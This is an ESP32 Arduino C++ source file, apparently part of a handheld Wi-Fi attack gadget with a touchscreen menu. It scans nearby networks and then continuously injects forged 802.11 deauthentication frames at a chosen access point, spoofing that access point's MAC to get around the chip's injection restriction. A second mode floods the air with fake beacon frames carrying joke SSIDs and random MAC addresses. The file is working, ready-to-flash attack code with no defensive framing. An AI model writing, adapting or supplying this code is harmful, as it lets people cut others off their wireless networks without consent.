#include "PinConfig.h"
#include "TouchUI.h"
#include <Adafruit_GFX.h>
#include <Adafruit_ILI9341.h>
#include <Arduino.h>
#include <WiFi.h>
#include <stdint.h>

extern "C" {
#include "esp_system.h"
#include "esp_wifi.h"
#include "esp_wifi_types.h"
}

#ifndef ILI9341_CYAN
#define ILI9341_CYAN 0x07FF
#endif
#ifndef ILI9341_BLACK
#define ILI9341_BLACK 0x0000
#endif
#ifndef ILI9341_WHITE
#define ILI9341_WHITE 0xFFFF
#endif

extern Adafruit_ILI9341 tft;
extern int currentMenuIndex; // Used to detect exits if needed

bool isScanning = false;
int foundNetworks = 0;
int selectedWifiIndex = 0;
bool isDeauthing = false;
extern bool isInSubMenu;
void drawMenu(); // External function from main file
bool isSpamming = false;
String ssidList[] = {"404_SSID_Not_Found",    "Free_WiFi_Promise",
                     "PrettyFlyForAWiFi",     "Wi-Fight_The_Power",
                     "Definitely_Not_A_Spy",  "Loading...",
                     "I_AM_Watching_You",     "NSA_Surveillance_Van",
                     "Router?IHardlyKnewHer", "ShutUpAndConnect",
                     "Mom_UseThisOne",        "OopsAllSSID",
                     "ItHurtsWhen_IP",        "IPFreely",
                     "NoInternetHere",        "Pikachu_Used_WiFi",
                     "Quantum_Tunnel",        "Meme_LANd"};
const int ssidCount = sizeof(ssidList) / sizeof(ssidList[0]);

uint8_t beaconPacket[128] = {
    0x80, 0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0x01, 0x02,
    0x03, 0x04, 0x05, 0x06, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0xc0, 0x6c,
    0x83, 0x51, 0xf7, 0x8f, 0x0f, 0x00, 0x00, 0x00, 0x64, 0x00, 0x01, 0x04,
    0x00, 0x06, 0x72, 0x72, 0x72, 0x72, 0x72, 0x72, 0x01, 0x08, 0x82, 0x84,
    0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c, 0x03, 0x01, 0x04};

void setupWifiScanner() {
  tft.fillScreen(ILI9341_BLACK);
  tft.setTextColor(ILI9341_WHITE);
  tft.setTextSize(2);
  tft.setCursor(10, 10);
  tft.print("WiFi Scanner");
  tft.drawLine(10, 30, 230, 30, ILI9341_WHITE);

  tft.setTextSize(1);
  tft.setCursor(10, 40);
  tft.print("Initializing WiFi...");

  WiFi.mode(WIFI_STA);
  WiFi.setTxPower(WIFI_POWER_19_5dBm); // ESP32 Wi-Fi gücünü maksimuma zorla
  WiFi.disconnect(true, true);         // Ensure radio is completely clean
  delay(500);                          // Give the radio time to initialize
  isScanning = false;
}

void drawWifiList() {
  tft.fillRect(0, 40, 240, 280, ILI9341_BLACK); // Clear list area
  if (foundNetworks == 0) {
    tft.setCursor(10, 60);
    tft.setTextColor(ILI9341_RED);
    tft.print("No networks found.");
    tft.setCursor(10, 300);
    tft.setTextColor(ILI9341_CYAN);
    tft.print("Tap LEFT to exit");
    return;
  }

  tft.setCursor(10, 45);
  tft.setTextColor(ILI9341_GREEN);
  tft.print("Found ");
  tft.print(foundNetworks);
  tft.print(" networks!");

  // Paging logic: show up to 10 networks, center around selected
  int startIdx = (selectedWifiIndex - 4 > 0) ? selectedWifiIndex - 4 : 0;
  int rawEnd = startIdx + 10;
  int endIdx = (foundNetworks < rawEnd) ? foundNetworks : rawEnd;

  if (endIdx - startIdx < 10 && foundNetworks > 10) {
    startIdx = (foundNetworks - 10 > 0) ? foundNetworks - 10 : 0;
  }

  for (int i = startIdx; i < endIdx; ++i) {
    int yPos = 65 + ((i - startIdx) * 15);
    tft.setCursor(5, yPos);

    if (i == selectedWifiIndex) {
      tft.setTextColor(ILI9341_BLACK, ILI9341_WHITE); // Highlight
    } else {
      tft.setTextColor(ILI9341_WHITE, ILI9341_BLACK);
    }

    tft.print(i + 1);
    tft.print(":");

    String ssid = WiFi.SSID(i);
    if (ssid.length() > 12)
      ssid = ssid.substring(0, 12) + "..";
    while (ssid.length() < 14)
      ssid += " "; // Pad
    tft.print(ssid);

    tft.print(WiFi.RSSI(i));
    tft.print(" ");
    tft.print(WiFi.encryptionType(i) == WIFI_AUTH_OPEN ? " " : "*");
  }

  tft.setTextColor(ILI9341_CYAN, ILI9341_BLACK);
  tft.setCursor(10, 290);
  tft.print("UP/DWN: Select  ENT: Deauth");
  tft.setCursor(10, 305);
  tft.print("LEFT: Exit");
}

void sendDeauthPacket(uint8_t *bssid) {
  static uint16_t seq = 0;

  // 802.11 Deauthentication Packet
  uint8_t deauthPacket[26] = {
      0xc0,     0x00,     0x00,     0x00, // Frame Control, Duration
      0xff,     0xff,     0xff,     0xff,
      0xff,     0xff, // Destination (Broadcast)
      bssid[0], bssid[1], bssid[2], bssid[3],
      bssid[4], bssid[5], // Source (AP)
      bssid[0], bssid[1], bssid[2], bssid[3],
      bssid[4], bssid[5], // BSSID
      0x00,     0x00,     // Sequence / Fragment number
      0x07,     0x00      // Reason code (7 = Class 3 frame received from
                          // nonassociated STA)
  };

  // Increment sequence number to prevent packets from being dropped as
  // duplicates
  deauthPacket[22] = (seq % 0xFF);
  deauthPacket[23] = (seq / 0xFF);
  seq++;

  // Bypass ESP32 Core restriction: Set our AP MAC to the target's MAC
  // so the ESP-IDF blob allows injecting a Deauth frame from "itself"
  esp_wifi_set_mac(WIFI_IF_AP, bssid);

  esp_err_t err =
      esp_wifi_80211_tx(WIFI_IF_AP, deauthPacket, sizeof(deauthPacket), false);
  if (err != ESP_OK) {
    Serial.printf("Deauth TX Error: %d\n", err);
  }
}

void runWifiScanner(TouchDirection dir) {
  if (!isScanning) {
    tft.fillRect(0, 40, 240, 20, ILI9341_BLACK);
    tft.setCursor(10, 40);
    tft.setTextColor(ILI9341_YELLOW);
    tft.print("Scanning networks...");

    foundNetworks = WiFi.scanNetworks(false, true);
    isScanning = true;
    selectedWifiIndex = 0;
    isDeauthing = false;

    drawWifiList();
  }

  if (isDeauthing) {
    // Sync to target channel before firing
    int32_t channel = WiFi.channel(selectedWifiIndex);
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);

    // Send rapid deauth packets
    uint8_t *bssid = WiFi.BSSID(selectedWifiIndex);
    sendDeauthPacket(bssid);
    delay(10); // Throttle slightly

    // Check for exit
    if (dir == TOUCH_LEFT || dir == TOUCH_ENTER) {
      isDeauthing = false;
      drawWifiList();
      delay(300);
    }
    return;
  }

  // Handle Navigation
  if (dir != TOUCH_NONE) {
    if (dir == TOUCH_DOWN && selectedWifiIndex < foundNetworks - 1) {
      selectedWifiIndex++;
      drawWifiList();
    } else if (dir == TOUCH_UP && selectedWifiIndex > 0) {
      selectedWifiIndex--;
      drawWifiList();
    } else if (dir == TOUCH_ENTER && foundNetworks > 0) {
      isDeauthing = true;
      tft.fillRect(0, 40, 240, 280, ILI9341_BLACK);
      tft.setCursor(10, 100);
      tft.setTextColor(ILI9341_RED);
      tft.setTextSize(2);
      tft.print("DEAUTHING:");
      tft.setCursor(10, 130);
      tft.setTextColor(ILI9341_YELLOW);
      tft.print(WiFi.SSID(selectedWifiIndex));

      tft.setTextSize(1);
      tft.setCursor(10, 200);
      tft.setTextColor(ILI9341_CYAN);
      tft.print("Tap LEFT/ENT to stop");

      // We must be in AP mode to inject management frames
      WiFi.disconnect(true, true);
      delay(100);
      WiFi.mode(WIFI_AP_STA);
      esp_wifi_set_promiscuous(true);
    } else if (dir == TOUCH_LEFT) {
      isInSubMenu = false;
      esp_wifi_set_promiscuous(false);
      WiFi.mode(WIFI_STA);
      drawMenu();
    }
    delay(150); // Debounce
  }
}

// ----------------------------------------------------
// Beacon Spam Implementation
// ----------------------------------------------------

void setupBeaconSpam() {
  tft.fillScreen(ILI9341_BLACK);
  tft.setTextColor(ILI9341_WHITE);
  tft.setTextSize(2);
  tft.setCursor(10, 10);
  tft.print("Beacon Spam");
  tft.drawLine(10, 30, 230, 30, ILI9341_WHITE);

  tft.setTextSize(1);
  tft.setCursor(10, 40);
  tft.print("Initializing Promiscuous AP Mode");
  delay(500);

  // ESP32 requires specific initialization for raw frame injection
  wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
  esp_wifi_init(&cfg);
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(WIFI_MODE_AP);
  esp_wifi_set_max_tx_power(78); // 78 * 0.25 = 19.5 dBm (Maksimum ESP32 gücü)
  esp_wifi_start();
  esp_wifi_set_promiscuous(true);

  isSpamming = false;
}

void runBeaconSpam(TouchDirection dir) {
  if (!isSpamming) {
    tft.setCursor(10, 60);
    tft.setTextColor(ILI9341_YELLOW);
    tft.print("[*] Broadcasting false networks");

    tft.setCursor(10, 80);
    tft.setTextColor(ILI9341_GREEN);
    tft.print("List configured:");

    int lines = min(ssidCount, 12);
    tft.setTextColor(ILI9341_LIGHTGREY);
    for (int i = 0; i < lines; i++) {
      tft.setCursor(10, 100 + (i * 12));
      tft.print("- ");
      tft.print(ssidList[i]);
    }

    tft.setCursor(10, 300);
    tft.setTextColor(ILI9341_CYAN);
    tft.print("Tap anywhere to stop & exit");

    isSpamming = true;
  } else {
    // Active Spamming loop logic (similarly to original ESP32-DIV)
    uint8_t channel = random(1, 14);
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);

    // Randomize MAC address
    for (int i = 10; i <= 21; i++) {
      beaconPacket[i] = random(256);
    }

    // Pick random SSID
    String randomSSID = ssidList[random(ssidCount)];
    int ssidLength = randomSSID.length();
    beaconPacket[37] = ssidLength;

    for (int i = 0; i < ssidLength; i++) {
      beaconPacket[38 + i] = randomSSID[i];
    }

    for (int i = 38 + ssidLength; i <= 43; i++) {
      beaconPacket[i] = 0x00;
    }

    beaconPacket[56] = channel;

    // Inject frames multiple times to ensure delivery
    esp_wifi_80211_tx(WIFI_IF_AP, beaconPacket, 57, false);
    esp_wifi_80211_tx(WIFI_IF_AP, beaconPacket, 57, false);
    esp_wifi_80211_tx(WIFI_IF_AP, beaconPacket, 57, false);

    delay(10);
  }
}
